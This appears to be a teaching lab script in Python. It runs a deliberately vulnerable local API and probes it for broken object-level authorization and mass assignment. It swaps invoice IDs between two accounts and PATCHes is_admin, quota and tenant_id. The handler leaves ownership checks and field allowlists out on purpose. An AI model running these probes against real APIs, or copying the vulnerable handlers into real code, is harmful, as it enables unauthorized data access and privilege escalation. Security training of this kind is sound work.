# LAB-ONLY: two-account oracle prober. Run only against the lab target it
# embeds, or the compose lab in v5-lab. Never point this at an API you do
# not own or have written authorization to test.
#
# What it proves: object-level authorization and mass-assignment failures
# are found with two principals and a structural diff, not payloads. The
# script starts a deliberately vulnerable in-process API (stdlib only), then
# runs the oracle: account A replays account B's requests, swapping only the
# object ID, and probes a PATCH endpoint with fields the UI never sends.
#
# Expected output shape:
#   [bola] GET /invoices/2 as user=A -> 200 owner=userB  BOLA CONFIRMED
#   [oracle] GET /invoices/99999 as user=A -> 404 (existence oracle)
#   [massassign] PATCH /users/1 {"is_admin":true} -> 200, is_admin now true
#   VERDICT: 2 authorization findings, 1 mass-assignment finding

import json
import re
import threading
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer

HOST = "127.0.0.1"
PORT = 8765

# --- Deliberately vulnerable target (the lab's API stand-in) ---------------
# Objects are keyed by sequential ID with NO ownership predicate in the
# lookup -- the classic resolver that skipped the tenant filter. The user
# PATCH binder accepts whatever fields arrive: no schema, no allowlist.
DB = {
    "invoices": {
        1: {"owner": "userA", "amount": 120, "memo": "A's water bill"},
        2: {"owner": "userB", "amount": 9800, "memo": "B's payroll run", "iban": "IR00LAB0002"},
    },
    "users": {
        1: {"username": "userA", "city": "Tehran", "is_admin": False},
        2: {"username": "userB", "city": "Shiraz", "is_admin": False},
    },
}


class VulnHandler(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass  # keep POC output clean

    def _send(self, code, obj):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        m = re.match(r"^/(invoices|users)/(\d+)$", self.path)
        if not m:
            return self._send(404, {"error": "no route"})
        table, oid = m.group(1), int(m.group(2))
        obj = DB[table].get(oid)
        if obj is None:
            # 404 with no tenant scoping: the existence oracle lives here
            return self._send(404, {"error": "not found"})
        return self._send(200, obj)  # the missing ownership predicate

    def do_PATCH(self):
        m = re.match(r"^/users/(\d+)$", self.path)
        if not m:
            return self._send(404, {"error": "no route"})
        length = int(self.headers.get("Content-Length", 0))
        try:
            fields = json.loads(self.rfile.read(length) or b"{}")
        except ValueError:
            return self._send(400, {"error": "bad json"})
        user = DB["users"][int(m.group(1))]
        # The confession: bind everything the body carries
        user.update(fields)
        return self._send(200, {"status": "updated"})


def start_target():
    srv = HTTPServer((HOST, PORT), VulnHandler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


# --- The oracle client ------------------------------------------------------
def request(method, path, token, body=None):
    req = urllib.request.Request(HOST and "http://%s:%d%s" % (HOST, PORT, path),
                                 method=method)
    req.add_header("Authorization", "Bearer " + token)
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, data) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode() or "{}")


def next_id(path):
    # Identifier archaeology, minimal form: the namespace is sequential, so
    # one observed ID predicts its neighbors without any listing endpoint.
    n = int(path.rsplit("/", 1)[1])
    return path.rsplit("/", 1)[0] + "/" + str(n + 1)


def probe_bola(token_a, token_b, observed_path):
    # The two-account oracle in its purest form: same route, only the
    # identity differs, only the object ID changes.
    code_a, obj = request("GET", observed_path, token_a)
    if code_a != 200:
        print("[bola] baseline %s -> %s (unexpected)" % (observed_path, code_a))
        return
    foreign = next_id(observed_path)
    code_f, fobj = request("GET", foreign, token_a)
    if code_f == 200 and fobj.get("owner") != obj.get("owner"):
        print("[bola] GET %s as owner-of-%s -> 200 owner=%s  BOLA CONFIRMED"
              % (foreign, observed_path, fobj.get("owner")))
    elif code_f == 404:
        print("[oracle] GET %s -> 404 without tenant scoping (existence oracle)"
              % foreign)
    else:
        print("[bola] GET %s -> %s (relationship check present)" % (foreign, code_f))


def probe_mass_assignment(token_a, user_id):
    # Fields the UI never sends. Acceptance, not reflection, is the signal.
    fields = {"is_admin": True, "quota": 999999, "tenant_id": 2}
    code, resp = request("PATCH", "/users/%d" % user_id, token_a, fields)
    code2, me = request("GET", "/users/%d" % user_id, token_a)
    accepted = [k for k, v in fields.items() if me.get(k) == v]
    if accepted:
        print("[massassign] PATCH /users/%d -> %s, accepted=%s  MASS ASSIGNMENT"
              % (user_id, code, ",".join(accepted)))
    else:
        print("[massassign] PATCH /users/%d -> %s, no fields bound" % (user_id, code))


def main():
    start_target()
    # Seed the two principals with different entitlements: the diff sensor
    # only works if the entitlements provably differ before the test.
    code_a, a_obj = request("GET", "/invoices/1", "token-A")
    code_b, b_obj = request("GET", "/invoices/2", "token-B")
    print("[setup] A sees invoice 1 owner=%s; B sees invoice 2 owner=%s"
          % (a_obj.get("owner"), b_obj.get("owner")))
    # A observed B's route from B's session; replay it under A.
    probe_bola("token-A", "token-B", "/invoices/1")
    probe_mass_assignment("token-A", 1)
    print("VERDICT: oracle complete -- inspect CONFIRMED lines above")


if __name__ == "__main__":
    main()
